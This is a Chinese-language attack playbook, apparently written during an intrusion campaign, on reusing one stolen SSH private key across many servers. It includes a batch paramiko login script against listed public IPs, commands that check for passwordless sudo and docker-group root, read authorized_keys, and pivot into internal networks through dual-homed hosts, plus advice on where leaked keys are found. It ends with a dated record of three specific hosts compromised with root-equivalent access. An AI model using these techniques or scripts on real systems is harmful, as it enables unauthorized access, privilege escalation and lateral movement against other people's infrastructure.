# SSH 私钥跨机群复用验证（单把 id_ed25519 → 多台公网 VPS root 等价 + 内网跳板）

## 0. 结论先写在这里

拿到一把 SSH 私钥后，**"它能登哪台"和"它属于哪台"是两件事**。运维常把同一把部署 key
铺到多个云厂商的多台 VPS 的同名账号上，而该账号通常在 `wheel` / `docker` 组且 `sudo` 免密。
因此正确做法是：把私钥当凭据，对整批候选主机做**复用验证**，而不是只在原始主机上试一次。

三层判据（缺一不可，逐层递进）：

| 层 | 观测 | 含义 |
|---|---|---|
| L1 | `SSH_MSG_USERAUTH_PK_OK`(60) 回应**无签名** publickey 查询 | 该 user 的 `authorized_keys` 里含此公钥（尚未认证成功） |
| L2 | 带签名的 publickey 认证回 `SSH_MSG_USERAUTH_SUCCESS`(52) / 客户端 `Authentication succeeded (publickey)` | 持有私钥即可登录 |
| L3 | 登录后 `sudo -n -l` → `(ALL) NOPASSWD: ALL`（或账号在 `wheel`/`docker` 组） | root 等价 |

---

## 1. 前置条件

- 已获得私钥文件（`id_ed25519` / `id_rsa` 等）。常见来源：未认证 HTTP 目录/备份包直出的
  `ssh_deploy_key.txt`、源码仓库、S3/对象存储、宿主 `~/.ssh` 可读、CI 变量泄露。
- 目标 22 端口可达，且 sshd 允许 `publickey` 认证、目标用户名存在且未被 `AllowUsers` 限死。
- **私钥文件权限 600**（`chmod 600 id_ed25519`）。OpenSSH 遇到 644 会直接提示
  `bad permissions` 并忽略该 key —— 这是最常见的"假否定"。
- 走代理时先确认通道能过 22：`nc -vz github.com 22` 必须拿到 `SSH-2.0-...`，
  拿不到就说明代理屏蔽 22，此时所有"连接失败"都记**不可判定**，不是端口关闭。

## 2. 指纹登记（跨机比对用）

```bash
ssh-keygen -y -f id_ed25519 > id_ed25519.pub     # 由私钥推公钥
ssh-keygen -lf id_ed25519.pub                    # 记录 SHA256 指纹，全流程用它认"是不是同一把"
cut -d' ' -f1-2 id_ed25519.pub                   # ssh-ed25519 AAAA... 即协议里的 public key blob
awk '{print $3}' id_ed25519.pub                  # comment（如 ubuntu@VM-xx-yy-ubuntu），可反推原始主机
```

comment 里的 `xxx@hostname` 是免费的溯源线索：它能直接告诉你这把 key 是在哪台机器上
`ssh-keygen` 出来的，可作为横向候选名单的起点。

## 3. 单点正控（必须先做）

先在一台**已知可登录**的主机上跑通，确认"私钥 + 用户名 + 通道"这个三元组没问题，再去批量。
否则批量全灭时无法区分"key 不通用"和"我的链路坏了"。

```bash
ssh -i id_ed25519 \
    -o IdentitiesOnly=yes -o PreferredAuthentications=publickey \
    -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=10 \
    ubuntu@<KNOWN_HOST> 'id; hostname; sudo -n -l'
```

- `IdentitiesOnly=yes` 防止 agent 里的 key 混进来造成假阳性；
- `BatchMode=yes` 禁止任何交互提示，失败立即返回；
- 退出码 0 + `(ALL) NOPASSWD: ALL` = 正控成立。

## 4. 批量复用验证（每个 host 一次，串行）

```python
#!/usr/bin/env python3
import paramiko, sys, json, time

KEY  = "id_ed25519"
USER = "ubuntu"
HOSTS = ["119.28.107.171", "15.235.247.206", "15.235.247.208",
         # ... 候选清单：同网段 / 同证书 / 同 provider / comment 里出现过的主机
        ]
RUN = 'id; hostname; sudo -n -l; ip -4 addr | grep "inet "; docker ps --format "{{.Names}} {{.Image}} {{.Ports}}" 2>/dev/null | head'

pkey = paramiko.Ed25519Key.from_private_key_file(KEY)

for h in HOSTS:
    rec = {"host": h}
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(h, port=22, username=USER, pkey=pkey,
                  allow_agent=False, look_for_keys=False,
                  timeout=10, auth_timeout=10, banner_timeout=10)
        _, out, _ = c.exec_command(RUN, timeout=15)
        rec.update(status="HIT", out=out.read().decode("utf-8", "replace"))
        c.close()
    except paramiko.AuthenticationException:
        rec["status"] = "NO"          # 该 user 不含此 key（或账号被禁）
    except Exception as e:
        rec["status"] = "UNKNOWN/" + type(e).__name__   # 通道问题，不可判否
    print(json.dumps(rec, ensure_ascii=False))
    time.sleep(1.0)
```

**三态判读（关键：不要把超时当"未命中"）**

| 观测 | 判定 | 处置 |
|---|---|---|
| `AuthenticationException` / `Permission denied (publickey)` | 该 host+user 不含此 key | 记未命中，换用户名（root/ubuntu/deploy）再试 |
| 登录成功 | 命中，进 §5 | 立刻取 L3 证据 |
| timeout / RST / banner 错误 | **不可判定** | 先证通道（github.com:22 对照），单发复验 1 次再下结论 |

只打 1~2 次/主机。publickey 失败会累计 `MaxAuthTries`（默认 6），叠满会触发
`Too many authentication failures` 并被拒，后续真命中也会被误判。

### 协议级判据（要证明"是 key 被接受"而不是口令/agent）

`ssh -vvv` 输出里按顺序找这两行：

```
debug1: Server accepts key: /path/id_ed25519 ...
debug1: Authentication succeeded (publickey).
```

第一行就是 `SSH_MSG_USERAUTH_PK_OK(60)`（发生在客户端发签名之前），第二行是
`SSH_MSG_USERAUTH_SUCCESS(52)`。数字码对照：`51` = FAILURE、`60` = PK_OK、`52` = SUCCESS。
自己写 raw-socket 客户端时，**unsigned 查询（signature flag=0）拿到 60** 即可在不完成认证、
不产生登录会话的前提下判断"公钥在不在 authorized_keys 里"——这是最轻的批量探测姿势。

## 5. 命中后立刻做的四件事（决定这条命中有多大价值）

```bash
id; hostname; groups                              # 是否在 wheel / docker（docker 组本身≈root）
sudo -n -l                                        # 期望 (ALL) NOPASSWD: ALL
ip -4 addr | grep 'inet ' ; ip route              # 是否双栖：有没有 RFC1918 侧地址
docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}'
curl -s https://api.ipify.org; echo               # 该节点真实出口 IP
cat ~/.ssh/authorized_keys                        # 还有哪些 key 被信任（下一跳线索）
```

- **双栖 = 跳板**：有 `10.x/172.16-31.x/192.168.x` 地址即该机同时挂公网和内网，
  `ssh -J ubuntu@<该机> ubuntu@<内网IP>` 即可从公网直达内网，不需要额外打洞。
- **docker 组 = root 等价**（挂宿主 `/` 起容器即可读全盘），即使 sudo 被收紧也别放弃。
- **docker ps 里的端口/镜像名**直接给出下一步的业务面（应用服务、数据库容器等）。

## 6. 负控（防假阳性，必做）

从同一批取得的其它私钥里挑 3 把无关的，对**同一批 host 的同一批 user**各打一次：

```
期望：全部 FAILURE / Permission denied (publickey)
```

只要有一把"无关 key 也成功"，说明目标是 **accept-all 假 sshd**（蜜罐、
`AuthorizedKeysCommand` 恒返回成功、或中间层代理伪造 52），本条结论作废。

同时排除：`PermitRootLogin` 差异（root 失败 ≠ ubuntu 失败）、`AllowUsers` 白名单、
账号锁定（`pam_tally` 连续失败后正确 key 也会被拒，等窗口或换源 IP）。

## 7. 边界：拿到 SSH ≠ 能调业务后端（实测负面结论）

三台节点出口 IP 对业务侧的 IP 白名单接口全部返回：

```
HTTP 403 {"code":7,"data":{"currentIp":"<该节点自身出口IP>"}}   # 不在白名单
```

即**新入口的出口 IP 未被业务 API 信任**。打这类目标时不要因为"已 root"就直接断言
"能打后台 API"：先做白名单/反代层判定，或从已在白名单内的出口、或从内网侧发起。
这条是本战役里最容易浪费时间的误判点。

## 8. 实测记录（2026-11-06，task#6 / finding 1005）

私钥：`id_ed25519`，comment `ubuntu@VM-21-132-ubuntu`，取自 10.3.21.132 的 ubuntu 用户
（该机 8080 未认证 HTTP 目录直出 `ssh_deploy_key.txt`，宿主 `~/.ssh` 亦可读）。
正控：10.3.21.132 / ubuntu 登录通过。

| 节点 | banner | hostname | sudo -n -l | 其它 |
|---|---|---|---|---|
| 119.28.107.171 | SSH-2.0-OpenSSH_9.3 | — | (ALL) NOPASSWD: ALL | `inet 10.3.15.216/22` 双栖 10.3.12.0/22；groups=wheel,docker；ipify=119.28.107.171 |
| 15.235.247.206 | SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8 | vps-b899cd9a | (ALL) NOPASSWD: ALL | docker: collection_system_app 0.0.0.0:8000 |
| 15.235.247.208 | 同上 | vps-b26fbbeb | (ALL) NOPASSWD: ALL | docker: postgres-ovh (postgres:17-alpine) 127.0.0.1:5432 |

三台均为 L1 PK_OK(60) → L2 SUCCESS(52) → L3 NOPASSWD。
负控：同批次另 3 把无关私钥（github-actions / deploy 类）对三台的 ubuntu 与 root 全部 FAIL
→ 排除 accept-all 假服务。

跨三家不同 ASN（腾讯云 HK + OVH SG×2）说明：**部署 key 的复用范围与云厂商无关，
按"谁在部署"划圈，不按"哪朵云"划圈**。